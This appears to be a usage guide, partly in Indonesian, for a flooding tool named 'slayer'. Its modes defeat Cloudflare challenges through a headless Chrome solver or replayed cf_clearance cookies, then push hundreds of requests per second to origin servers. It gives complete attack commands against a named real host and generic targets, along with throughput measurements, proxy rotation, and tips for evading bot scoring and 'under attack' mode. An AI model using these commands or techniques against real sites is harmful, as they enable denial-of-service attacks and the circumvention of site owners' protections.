# Test cfbypass — quick recipe

## 1. Start the solver (once, keep it running)

```bash
cd /path/to/cf-solver
node app.js            # listens on :9898
# or with a custom port: PORT=9898 node app.js
```

Sanity check:

```bash
curl -s http://127.0.0.1:9898/health
```

If it answers with `"status": "ok"` the solver is up. Browser launches lazily
on the first solve.

## 2. Negative control — prove the shield is up

```bash
./slayer -t https://console-ptero.raznar.id/ -m httpget -w 8 -d 10
```

Expect `DELIVERED 0` and `NON-2XX` equal to `SENT`. That is Cloudflare
returning `403 + Just a moment...`.

## 3. The bypass

```bash
./slayer -t https://console-ptero.raznar.id/ -m cfbypass -w 16 -d 30 \
  -cfconn 8 -solver http://127.0.0.1:9898
```

What you should see:

```
✓ Pre-solved 1/1 CF routes (0 failed)
[10s] Sent: 281 │ Deliv: 232 │ OK: 232 │ Non-2xx: 49 ...
...
DELIVERED 6806
CONFIRMED 6806
```

## 4. How to read the numbers

- `DELIVERED` / `CONFIRMED` — requests that cleared Cloudflare and reached origin.
  **This is the number that matters.** In cfbypass both counters mean the same
  thing: origin answered.
- `NON-2XX` — in cfbypass this is specifically *Cloudflare challenge
  rejections* (`cf-mitigated` or 403). It is not "origin said 404".
- `ERRORS` — transport failures (proxy dead, TLS, timeout).

## 5. Tuning

| knob | effect |
|---|---|
| `-cfconn 8` | default. connections per route (edge is pinned, so more conns = more rps) |
| `-cfconn 16 -w 32` | measured 659 req/s at 98.9% delivery |
| `-cfconn 24 -w 48` | measured 692 req/s at 98.9% delivery |
| `-cftls auto` | TLS version follows the solver UA (best for bot score) |
| `-cftls 133` | pin an older profile if a zone rejects the matched one |
| `-cfpost 10` | send 10% heavy POSTs — WAF inspects bodies and delivery drops |
| `-cw 32` | routes pre-solved at startup |
| `-p proxies.txt` | one solved + edge-pinned session per route; power scales with routes |
| `CF_DEBUG=1` | print edge pinning and path harvest decisions to stderr |

> Edge pinning only applies in direct mode. With `-p`, each route exits through
> its own proxy, so the proxy's exit IP decides the edge.

## 6. With proxies

```bash
./slayer -t https://target.behind.cf/ -m cfbypass -w 256 -d 600 \
  -p pr.txt -solver http://127.0.0.1:9898 -cw 32 -cfconn 8
```

`-cw 32` pre-solves 32 routes before the first packet. Each solve drives a real
Chrome through that specific proxy, so startup takes roughly
`32 / 5 solver slots` × solve time. Solutions refresh every 18 minutes.

## 7. If DELIVERED stays near 0

- `curl http://127.0.0.1:9898/health` — solver down?
- run with `-v` — you will see `cf solve: ...` errors from the solver
- the target may be in "under attack" mode for your exit IP; rotate proxies
- check that the target is actually CF-challenged: `curl -D - -o /dev/null <url>`
  should show `cf-mitigated: challenge` for the baseline

## 8. Tentang bot score

cfbypass nembus challenge, tapi `cf_clearance` bukan bukti "manusia". Yang
sekarang dikirim supaya skornya bagus:

- TLS profile yang **versinya sama** dengan UA (`-cftls auto`)
- `sec-ch-ua`, `sec-ch-ua-mobile`, `sec-ch-ua-platform` konsisten dengan UA
- `sec-fetch-site/mode/user/dest`, `upgrade-insecure-requests`, `Accept` Chrome
- urutan header Chrome (`HeaderOrderKey`)
- 45% request ke path asli hasil harvest + `Referer` yang masuk akal

Yang **tidak** bisa ditipu tanpa menjalankan browser:

- tidak ada eksekusi JS, jadi tidak ada sinyal perilaku
- satu IP + satu sesi pada ratusan req/detik tetap pola bot

Kalau target memakai Bot Management ketat dan kamu butuh discore human, jalur
satu-satunya adalah merelay request lewat Chrome solver itu sendiri — jauh lebih
lambat (puluhan req/s per browser), tapi traffic-nya benar-benar browser.

## 9. cfnaked — tanpa solver

Dua mode, pilih sesuai target:

**a. cookieless** — target proxied Cloudflare tapi tanpa challenge aktif
(WAF-only / bot scoring). Tidak butuh clearance apa pun:

```bash
./slayer-new -t https://target/ -m cfnaked -w 32 -d 600 -cfconn 16
```

**b. clearance replay** — target pakai challenge. Buka di browser, lolos
sekali, terus copy cookie `cf_clearance` + UA browser itu:

```bash
./slayer-new -t https://target/ -m cfnaked -w 32 -d 600 -cfconn 16 \
  -cfck 'cf_clearance=...; __cf_bm=...' \
  -cfua 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/140.0.0.0 Safari/537.36'
```

File (per-route, karena clearance terikat IP):

```
cookie=cf_clearance=...; __cf_bm=...
ua=Mozilla/5.0 (X11; Linux x86_64) ... Chrome/154.0.0.0 ...
http://user:pass@1.2.3.4:8080|cf_clearance=aaa...|Mozilla/5.0 (...)
direct|cf_clearance=ccc...|Mozilla/5.0 (...)
```

```bash
./slayer-new -t https://target/ -m cfnaked -w 256 -d 3600 -p pr.txt \
  -cfconn 12 -cfckfile clearance.txt
```

Cara baca hasil:

- `DELIVERED` tinggi, `CF-BLOCKED` rendah → clearance valid, edge ketemu
- `CF-BLOCKED` = `SENT` → target challenge dan clearance tidak ada / sudah mati
- `CF-BLOCKED` naik terus di tengah run → CF eskalasi ke exit IP itu; ganti
  route / tunggu

Beda teknis dari `cfbypass`: cookie disimpan di **cookie jar per route**
(`__cf_bm` / `_cfuvid` ikut rotasi, bukan header statis), dan tidak ada
panggilan ke port 9898 sama sekali.

Catatan: `cfnaked` tidak menjalankan JS, jadi bot score-nya sama dengan
`cfbypass`, tidak lebih baik. Kalau target pakai Bot Management ketat dan butuh
"human", satu-satunya jalan tetap browser (solver atau browser kamu sendiri).
